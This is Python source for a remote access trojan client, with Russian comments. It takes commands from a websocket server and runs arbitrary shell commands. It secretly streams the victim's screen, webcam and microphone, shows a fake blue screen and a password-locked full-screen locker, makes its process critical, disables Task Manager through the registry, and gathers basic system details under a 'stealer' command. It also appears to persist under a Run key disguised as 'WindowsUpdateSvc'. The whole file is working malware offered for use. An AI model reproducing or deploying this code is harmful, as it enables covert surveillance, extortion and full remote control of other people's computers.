import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections
import platform, getpass
from concurrent.futures import ThreadPoolExecutor

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None

HAVE_TK = False
try:
    import tkinter as tk
    HAVE_TK = True
except ImportError: pass

EXECUTOR = ThreadPoolExecutor(max_workers=10)
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except: return None

cfg = get_config()
if not cfg: sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

ws_conn = None
loop = None
_stream_state = {"running": False, "fps": 15, "quality": 50, "maxw": 800}
_mic_running = False
_cam_running = False
_locker_window = None
_audio_buffer = collections.deque()

def send_ws_json(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(json.dumps(payload)), loop)
        except: pass

def send_ws_bin(payload):
    if ws_conn and loop and loop.is_running():
        try: asyncio.run_coroutine_threadsafe(ws_conn.send(payload), loop)
        except: pass

# ---- ЭФФЕКТЫ ----
def run_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        root = tk.Tk()
        root.attributes("-fullscreen", True)
        root.configure(bg="#0000AA")
        tk.Label(root, text=":( Твой ПК столкнулся с проблемой.", fg="white", bg="#0000AA", font=("Segoe UI", 24)).pack(pady=100)
        tk.Label(root, text="Сбор данных...", fg="white", bg="#0000AA", font=("Segoe UI", 14)).pack()
        root.after(int(duration) * 1000, root.destroy)
        root.mainloop()
    threading.Thread(target=_show, daemon=True).start()

def run_flip():
    try:
        ctypes.windll.user32.keybd_event(0x12, 0, 0, 0)
        ctypes.windll.user32.keybd_event(0x28, 0, 0, 0)
        ctypes.windll.user32.keybd_event(0x28, 0, 2, 0)
        ctypes.windll.user32.keybd_event(0x12, 0, 2, 0)
    except: pass

def run_invert():
    try: ctypes.windll.user32.SystemParametersInfoW(0x1045, 1, None, 3)
    except: pass

def run_shake(duration=5):
    if not HAVE_TK: return
    def _show():
        root = tk.Tk()
        root.attributes("-fullscreen", True)
        root.configure(bg="black")
        tk.Label(root, text="ТРЯСКА!", fg="red", bg="black", font=("Arial", 50)).pack(expand=True)
        def shake():
            for _ in range(int(duration) * 10):
                x = 10 * (-1 if _ % 2 == 0 else 1)
                y = 10 * (-1 if _ % 2 == 0 else 1)
                root.geometry(f"+{x}+{y}")
                root.update()
                time.sleep(0.05)
            root.destroy()
        threading.Thread(target=shake, daemon=True).start()
        root.mainloop()
    threading.Thread(target=_show, daemon=True).start()

def run_locker(password, text):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists(): _locker_window.deiconify(); return
    _locker_window = tk.Tk()
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes("-topmost", True)
    _locker_window.configure(bg="black")
    _locker_window.protocol("WM_DELETE_WINDOW", lambda: None)
    tk.Label(_locker_window, text="⚠ ВНИМАНИЕ", fg="red", bg="black", font=("Consolas", 30, "bold")).pack(pady=50)
    tk.Label(_locker_window, text=text, fg="white", bg="black", font=("Consolas", 20), wraplength=1000).pack(pady=20)
    if password:
        tk.Label(_locker_window, text="Введите пароль для разблокировки:", fg="gray", bg="black", font=("Consolas", 14)).pack(pady=(30,5))
        pwd_entry = tk.Entry(_locker_window, show="*", font=("Consolas", 16), bg="#222", fg="white", insertbackground="white")
        pwd_entry.pack(pady=10)
        def check_pwd(event=None):
            if pwd_entry.get() == password:
                _locker_window.destroy()
                globals()['_locker_window'] = None
        pwd_entry.bind("<Return>", check_pwd)
        tk.Button(_locker_window, text="Разблокировать", command=check_pwd, bg="#333", fg="white").pack(pady=10)
    _locker_window.mainloop()

# ---- ЗАЩИТА ----
def make_critical():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] Процесс критический."})
    except: pass

def disable_taskmgr():
    try:
        if winreg:
            k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] Диспетчер отключен."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
        os._exit(0)
    except: os._exit(0)

# ---- СТРИМИНГ ----
def stream_screen():
    if not cv2 or not np: return
    _stream_state["running"] = True
    try:
        import mss
        with mss.mss() as sct:
            mon = sct.monitors[1]
            while _stream_state["running"]:
                t0 = time.time()
                img = np.array(sct.grab(mon))
                mw = _stream_state["maxw"]
                if img.shape[1] > mw:
                    r = mw / img.shape[1]
                    img = cv2.resize(img, (mw, int(img.shape[0]*r)))
                _, buf = cv2.imencode('.jpg', img, [int(cv2.IMWRITE_JPEG_QUALITY), _stream_state["quality"]])
                send_ws_bin(b"SCREEN:" + buf.tobytes())
                time.sleep(max(0.0, (1.0 / _stream_state["fps"]) - (time.time() - t0)))
    except: pass
    finally: _stream_state["running"] = False

def stream_webcam():
    global _cam_running
    if not cv2: return
    _cam_running = True
    cap = cv2.VideoCapture(0)
    while _cam_running:
        ret, frame = cap.read()
        if not ret: break
        frame = cv2.resize(frame, (640, 480))
        _, buf = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 50])
        send_ws_bin(b"WEBCAM:" + buf.tobytes())
        time.sleep(0.1)
    cap.release()
    _cam_running = False

def stream_mic():
    global _mic_running
    if not sd: return
    _mic_running = True
    def callback(indata, frames, time, status):
        if _mic_running:
            try:
                # Конвертируем и отправляем кусками по 4096 байт
                audio_int16 = (indata * 32767).astype(np.int16).tobytes()
                for i in range(0, len(audio_int16), 4096):
                    _audio_buffer.extend(audio_int16[i:i+4096])
                while len(_audio_buffer) >= 4096:
                    chunk = bytes(_audio_buffer.popleft() for _ in range(4096))
                    send_ws_bin(b"MIC:" + chunk)
            except: pass
    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype='float32', callback=callback, blocksize=1024):
            while _mic_running: time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Error: {e}"})
    finally:
        _mic_running = False
        _audio_buffer.clear()

# ---- ОБРАБОТЧИК КОМАНД ----
def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream": threading.Thread(target=stream_screen, daemon=True).start()
    elif name == "stop_stream": _stream_state["running"] = False
    elif name == "start_mic": threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_running = False
    elif name == "webcam_on": threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": _cam_running = False
    
    elif name == "bsod": run_bsod(int(args) if args.isdigit() else 5)
    elif name == "effect_flip": run_flip()
    elif name == "effect_invert": run_invert()
    elif name == "effect_shake": run_shake(int(args) if args.isdigit() else 5)
    elif name == "open_url":
        url = args
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
    elif name == "lock_pc":
        p = args.split("|||", 1)
        pwd = p[0].replace("lock_pc ", "").strip()
        txt = p[1] if len(p) > 1 else "Заблокировано"
        threading.Thread(target=run_locker, args=(pwd, txt), daemon=True).start()

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)
    
    elif name == "steal_start":
        info = f"OS: {platform.system()} {platform.release()}\nUser: {getpass.getuser()}\nHost: {socket.gethostname()}\nCWD: {os.getcwd()}"
        send_ws_json({"type": "log", "text": f"[STEALER]\n{info}"})

    else:
        try:
            flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
            r = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=flags).decode("cp866", errors="ignore")
            send_ws_json({"type": "log", "text": r})
        except Exception as e: pass

async def connect():
    global ws_conn, loop
    loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    while True:
        try:
            async with websockets.connect(url, max_size=100*1024*1024, ssl=ssl._create_unverified_context() if url.startswith("wss") else None) as ws:
                ws_conn = ws
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: EXECUTOR.submit(handle_command, d["cmd"])
                        except: pass
        except: pass
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
